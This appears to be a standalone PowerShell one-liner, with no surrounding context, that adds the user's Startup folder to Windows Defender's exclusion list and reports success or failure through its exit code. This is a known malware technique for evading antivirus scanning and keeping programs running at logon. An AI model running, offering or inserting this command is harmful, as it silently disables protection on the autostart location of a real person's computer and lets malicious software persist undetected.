$s=[Environment]::GetFolderPath('Startup'); try { Add-MpPreference -ExclusionPath $s -ErrorAction Stop; exit 0 } catch { exit 1 }
